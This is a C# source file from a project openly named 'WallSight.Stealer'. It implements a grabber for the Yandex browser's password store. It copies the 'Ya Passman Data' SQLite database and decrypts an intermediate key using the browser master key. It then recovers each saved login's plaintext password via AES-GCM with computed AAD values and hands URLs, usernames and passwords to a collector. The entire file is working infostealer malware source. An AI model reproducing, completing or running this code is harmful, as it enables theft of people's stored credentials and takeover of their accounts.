using System.Security.Cryptography;
using System.Text;
using Microsoft.Data.Sqlite;

namespace WallSight.Stealer.Core
{
    public class YandexGrabber : ChromiumGrabberBase
    {
        // Только Yandex
        protected override IEnumerable<(string Name, string Path)> Browsers =>
            [
                (
                    "Yandex",
                    Path.Combine(
                        Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
                        "Yandex\\YandexBrowser\\User Data"
                    )
                ),
            ];

        protected override void ProcessSingleFile(
            string name,
            string filePath,
            string dbType,
            byte[] masterKey
        )
        {
            if (dbType == "Ya Passman Data" && name == "Yandex")
            {
                ProcessYandexPasswords(name, filePath, masterKey);
            }
            else
            {
                base.ProcessSingleFile(name, filePath, dbType, masterKey);
            }
        }

        private void ProcessYandexPasswords(string browserName, string dbPath, byte[] masterKey)
        {
            string tempDb = Path.Combine(Path.GetTempPath(), $"{Guid.NewGuid():N}_YaPassman");
            try
            {
                using var src = File.Open(
                    dbPath,
                    FileMode.Open,
                    FileAccess.Read,
                    FileShare.ReadWrite | FileShare.Delete
                );
                using var dst = File.Create(tempDb);
                src.CopyTo(dst);
            }
            catch (Exception ex)
            {
                Collector.BrowserErrors.Add(
                    $"[{browserName}] Cannot copy Ya Passman Data: {ex.Message}"
                );
                return;
            }

            try
            {
                using var conn = new SqliteConnection($"Data Source={tempDb};Mode=ReadOnly");
                conn.Open();

                using var checkCmd = conn.CreateCommand();
                checkCmd.CommandText = "SELECT sealed_key FROM active_keys";
                var sealedK = checkCmd.ExecuteScalar() as string;
                if (!string.IsNullOrEmpty(sealedK))
                {
                    Collector.BrowserErrors.Add(
                        $"[{browserName}] Yandex master password set, skipping."
                    );
                    return;
                }

                byte[]? dataKey = null;
                using var keyCmd = conn.CreateCommand();
                keyCmd.CommandText = "SELECT value FROM meta WHERE key = 'local_encryptor_data'";
                if (keyCmd.ExecuteScalar() is byte[] blob)
                {
                    dataKey = DecryptYandexIntermediateKey(blob, masterKey);
                    if (dataKey == null || dataKey.Length != 32)
                    {
                        Collector.BrowserErrors.Add(
                            $"[{browserName}] Failed to derive Yandex data key."
                        );
                        return;
                    }
                }
                else
                {
                    Collector.BrowserErrors.Add($"[{browserName}] local_encryptor_data not found.");
                    return;
                }

                using var cmd = conn.CreateCommand();
                cmd.CommandText =
                    @"
                    SELECT origin_url, username_element, username_value, password_element, signon_realm, password_value, encryption_key_id
                    FROM logins";
                using var reader = cmd.ExecuteReader();
                while (reader.Read())
                {
                    try
                    {
                        string originUrl = reader.GetString(0);
                        string usernameElem = reader.GetString(1);
                        string usernameVal = reader.GetString(2);
                        string passwordElem = reader.GetString(3);
                        string signonRealm = reader.GetString(4);
                        byte[] encrypted = (byte[])reader.GetValue(5);
                        string? encryptionKeyId = reader.IsDBNull(6) ? null : reader.GetString(6);

                        var aadOptions = new List<byte[]>
                        {
                            ComputeYandexLoginAAD(
                                originUrl,
                                usernameElem,
                                usernameVal,
                                passwordElem,
                                signonRealm
                            ),
                            ComputeYandexLoginAAD(
                                "",
                                usernameElem,
                                usernameVal,
                                passwordElem,
                                signonRealm
                            ),
                            ComputeSha1Hash(Encoding.UTF8.GetBytes(signonRealm)),
                        };

                        if (!string.IsNullOrEmpty(encryptionKeyId))
                        {
                            byte[] keyIdBytes = Encoding.UTF8.GetBytes(encryptionKeyId);
                            var baseAad = ComputeYandexLoginAAD(
                                originUrl,
                                usernameElem,
                                usernameVal,
                                passwordElem,
                                signonRealm
                            );
                            var combined = new byte[baseAad.Length + keyIdBytes.Length];
                            Array.Copy(baseAad, 0, combined, 0, baseAad.Length);
                            Array.Copy(keyIdBytes, 0, combined, baseAad.Length, keyIdBytes.Length);
                            aadOptions.Add(combined);
                            aadOptions.Add(ComputeSha1Hash(keyIdBytes));
                        }

                        foreach (var aad in aadOptions)
                        {
                            string? password = DecryptValueWithAAD(encrypted, dataKey, aad);
                            if (password != null)
                            {
                                Collector.BrowserPasswords.Add(
                                    new BrowserPassword(originUrl, usernameVal, password)
                                );
                                break;
                            }
                        }
                    }
                    catch (Exception ex)
                    {
                        Collector.BrowserErrors.Add($"[{browserName}] Row error: {ex.Message}");
                    }
                }
            }
            catch (Exception ex)
            {
                Collector.BrowserErrors.Add(
                    $"[{browserName}] Ya Passman Data read error: {ex.Message}"
                );
            }
            finally
            {
                try
                {
                    File.Delete(tempDb);
                }
                catch { }
            }
        }

        private static byte[]? DecryptYandexIntermediateKey(byte[] encrypted, byte[] masterKey)
        {
            byte[] prefix = Encoding.ASCII.GetBytes("v10");
            int idx = IndexOf(encrypted, prefix);
            if (idx < 0)
            {
                Collector.BrowserErrors.Add("Yandex: v10 marker not found in local_encryptor_data");
                return null;
            }

            int start = idx + prefix.Length;
            const int blobLen = 96;
            if (encrypted.Length < start + blobLen)
            {
                Collector.BrowserErrors.Add("Yandex: encrypted intermediate key truncated");
                return null;
            }
            byte[] encryptedBlock = new byte[blobLen];
            Array.Copy(encrypted, start, encryptedBlock, 0, blobLen);

            byte[]? plaintext = DecryptAesGcmNoAad(encryptedBlock, masterKey);
            if (plaintext == null)
            {
                Collector.BrowserErrors.Add(
                    "Yandex: AES-GCM decryption failed for intermediate key"
                );
                return null;
            }

            byte[] expectedSig = [0x08, 0x01, 0x12, 0x20];
            if (
                plaintext.Length < expectedSig.Length
                || !plaintext.Take(expectedSig.Length).SequenceEqual(expectedSig)
            )
            {
                Collector.BrowserErrors.Add("Yandex: invalid protobuf signature on decrypted key");
                return null;
            }

            int keyStart = expectedSig.Length;
            if (plaintext.Length < keyStart + 32)
            {
                Collector.BrowserErrors.Add(
                    "Yandex: decrypted intermediate key shorter than 32 bytes"
                );
                return null;
            }
            byte[] dataKey = new byte[32];
            Array.Copy(plaintext, keyStart, dataKey, 0, 32);
            return dataKey;
        }

        private static byte[] ComputeYandexLoginAAD(
            string originUrl,
            string usernameElement,
            string usernameValue,
            string passwordElement,
            string signonRealm
        )
        {
            using var ms = new MemoryStream();
            using var writer = new BinaryWriter(ms);
            byte[] urlBytes = Encoding.UTF8.GetBytes(originUrl);
            byte[] uElemBytes = Encoding.UTF8.GetBytes(usernameElement);
            byte[] uValBytes = Encoding.UTF8.GetBytes(usernameValue);
            byte[] pElemBytes = Encoding.UTF8.GetBytes(passwordElement);
            byte[] realmBytes = Encoding.UTF8.GetBytes(signonRealm);

            writer.Write(urlBytes);
            writer.Write((byte)0);
            writer.Write(uElemBytes);
            writer.Write((byte)0);
            writer.Write(uValBytes);
            writer.Write((byte)0);
            writer.Write(pElemBytes);
            writer.Write((byte)0);
            writer.Write(realmBytes);

            byte[] data = ms.ToArray();
            using var sha1 = SHA1.Create();
            return sha1.ComputeHash(data);
        }

        private static byte[]? DecryptAesGcmNoAad(byte[] encryptedBlock, byte[] key)
        {
            try
            {
                const int nonceSize = 12;
                const int tagSize = 16;
                if (encryptedBlock.Length != nonceSize + 68 + tagSize)
                    return null;

                byte[] nonce = new byte[nonceSize];
                Array.Copy(encryptedBlock, 0, nonce, 0, nonceSize);
                byte[] tag = new byte[tagSize];
                Array.Copy(encryptedBlock, encryptedBlock.Length - tagSize, tag, 0, tagSize);
                int cipherLen = encryptedBlock.Length - nonceSize - tagSize;
                byte[] ciphertext = new byte[cipherLen];
                Array.Copy(encryptedBlock, nonceSize, ciphertext, 0, cipherLen);

                byte[] plain = new byte[cipherLen];
                using var aes = new AesGcm(key, tagSize);
                aes.Decrypt(nonce, ciphertext, tag, plain);
                return plain;
            }
            catch
            {
                return null;
            }
        }

        private static int IndexOf(byte[] source, byte[] pattern)
        {
            if (pattern.Length == 0)
                return 0;
            int max = source.Length - pattern.Length;
            for (int i = 0; i <= max; i++)
            {
                bool found = true;
                for (int j = 0; j < pattern.Length; j++)
                {
                    if (source[i + j] != pattern[j])
                    {
                        found = false;
                        break;
                    }
                }
                if (found)
                    return i;
            }
            return -1;
        }

        private static byte[] ComputeSha1Hash(byte[] data)
        {
            using var sha1 = SHA1.Create();
            return sha1.ComputeHash(data);
        }
    }
}
